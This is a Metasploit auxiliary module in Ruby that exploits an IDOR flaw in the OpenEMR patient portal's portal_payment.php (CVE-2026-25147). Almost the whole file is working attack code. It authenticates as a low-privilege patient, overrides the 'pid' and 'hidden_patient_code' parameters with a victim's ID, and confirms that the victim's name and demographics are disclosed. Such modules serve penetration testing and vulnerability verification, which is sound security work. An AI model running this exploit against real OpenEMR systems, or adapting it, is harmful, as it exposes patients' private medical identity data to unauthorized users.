##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR Patient Portal portal_payment.php pid IDOR Cross-Patient Disclosure',
        'Description' => %q{
          This module exploits an Insecure Direct Object Reference (IDOR) vulnerability
          in the OpenEMR patient portal (prior to 8.0.0.0) via
          portal/portal_payment.php. In affected builds (e.g. 7.0.4.0) the sink at
          lines 60-61 unconditionally honors the attacker-supplied 'pid' /
          'hidden_patient_code' request parameters even inside a portal patient
          session:

            $pid = $_REQUEST['pid'] ?? $pid;
            $pid = ($_REQUEST['hidden_patient_code'] ?? null) > 0 ? $_REQUEST['hidden_patient_code'] : $pid;

          A low-privilege portal patient can therefore request ?pid=<victim> and have
          the payment page adopt the victim patient context, leaking the victim's
          identity (name) and demographics. The 8.0.0.0 fix wraps the pid override in
          an if(!isPortal){...} guard so the pid stays pinned to the session patient.

          This module authenticates to the patient portal as an attacker patient,
          requests the payment page with an overridden pid, and confirms the
          cross-patient context adoption by detecting the effective pid the page
          adopts (hidden_patient_code) and/or the victim marker in the response.
          The confirm is read-only (GET only; no payment is submitted).
        },
        'Author' => [
          'AMENDER / Rezwanul Haque', # vulnerability research / PoC synthesis
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25147']
        ],
        'DisclosureDate' => 'Jan 01, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'The base path to the OpenEMR installation', '/']),
        OptString.new('USERNAME', [true, 'The attacker patient portal username', 'amndrA900100']),
        OptString.new('PASSWORD', [true, 'The attacker patient portal password', '']),
        OptString.new('EMAIL', [false, 'The attacker portal patient email (defaults to <USERNAME>@example.com)', '']),
        OptString.new('VICTIM_PID', [true, 'The victim patient internal pid to disclose', '900101']),
        OptString.new('VICTIM_MARKER', [false, 'Unique string expected in the victim record (e.g. victim last name)', 'AMNDRREC900101']),
        OptString.new('SITE', [true, 'The OpenEMR site ID', 'default'])
      ]
    )
  end

  # Exact disclosure/confirm pattern declared for this CVE (emitted verbatim on
  # a confirmed cross-patient adoption).
  CONFIRM_PATTERN =
    'in a portal session, ?pid=<victim> makes the page adopt the victim pid ' \
    "(hidden_patient_code=<victim>) and leak the victim's name; patched " \
    '(if(!isPortal)) keeps pid pinned to the session patient'.freeze

  def merge_cookies(jar, res)
    return jar unless res

    res.get_cookies.to_s.split(';').each do |kv|
      k, v = kv.strip.split('=', 2)
      jar[k] = v if k && !k.empty? && !v.nil?
    end
    jar
  end

  def jar_str(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  def portal_email
    e = datastore['EMAIL'].to_s
    return e unless e.empty?

    "#{datastore['USERNAME']}@example.com"
  end

  # Portal login: seed the PHP session via portal/index.php, then POST the
  # patient credentials to portal/get_patient_info.php (the real portal login
  # handler). Returns the cookie string on success, or nil on failure.
  def portal_login
    jar = {}

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'portal', 'index.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    unless res
      print_error('No response seeding the portal session.')
      return nil
    end
    merge_cookies(jar, res)

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'portal', 'get_patient_info.php'),
      'cookie' => jar_str(jar),
      'vars_post' => {
        'uname' => datastore['USERNAME'],
        'pass' => datastore['PASSWORD'],
        'passaddon' => portal_email,
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response to the portal login POST.')
      return nil
    end

    # Failure markers: the portal bounces back to index.php with a &w flag
    # (&w / &w&c / &w&p / &w&u) on bad credentials.
    location = res.headers['Location'].to_s
    if location.include?('&w')
      print_error('Portal authentication failed (check USERNAME / PASSWORD / EMAIL).')
      return nil
    end

    merge_cookies(jar, res)
    jar_str(jar)
  end

  # Extract the effective pid the payment page has adopted, as reflected in the
  # hidden_patient_code input value. Mirrors the reference PoC's effective_pid().
  def effective_pid(body)
    body.to_s.scan(/<input\b[^>]*hidden_patient_code[^>]*>/i).each do |tag|
      m = tag.match(/\bvalue\s*=\s*['"]?(\d+)/i)
      return m[1] if m
    end
    nil
  end

  def run
    vprint_status("Authenticating to the OpenEMR patient portal as '#{datastore['USERNAME']}'")
    cookies = portal_login
    return unless cookies

    print_good('Portal authentication succeeded.')

    victim_pid = datastore['VICTIM_PID'].to_s
    marker = datastore['VICTIM_MARKER'].to_s

    vprint_status("Requesting portal_payment.php with overridden pid=#{victim_pid}")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'portal', 'portal_payment.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'pid' => victim_pid,
        'hidden_patient_code' => victim_pid
      }
    )

    unless res
      print_error('No response from portal_payment.php.')
      return
    end

    body = res.body.to_s

    # If we were bounced to the login/auth screen, the payment page never rendered.
    if effective_pid(body).nil? && body.downcase.include?('login')
      print_error('Not authenticated to the portal payment context (redirected to login).')
      return
    end

    adopted_pid = effective_pid(body)
    vprint_status("Effective pid adopted by the payment page: #{adopted_pid.inspect}")

    # Confirm cross-patient adoption: the overridden victim pid must become the
    # effective patient code, and/or the victim marker must be disclosed.
    pid_adopted = !adopted_pid.nil? && adopted_pid == victim_pid
    marker_present = !marker.empty? && body.include?(marker)

    if pid_adopted || marker_present
      evidence = []
      evidence << "effective pid=#{adopted_pid}" if adopted_pid
      evidence << "victim marker '#{marker}'" if marker_present

      print_good("[+] CONFIRMED: CVE-2026-25147 cross-patient IDOR — portal session adopted victim pid=#{victim_pid} (#{evidence.join('; ')}).")
      # Emit the declared disclosure/confirm pattern verbatim as the evidence line.
      print_good(CONFIRM_PATTERN)

      report_vuln(
        host: rhost,
        port: rport,
        proto: 'tcp',
        name: name,
        refs: references,
        info: "Cross-patient IDOR via portal_payment.php pid override (victim pid #{victim_pid}; adopted pid #{adopted_pid})"
      )
    else
      print_error("Not confirmed: payment page did not adopt victim pid=#{victim_pid} (effective pid=#{adopted_pid.inspect}). Target appears patched (pid pinned to session patient).")
    end
  end
end
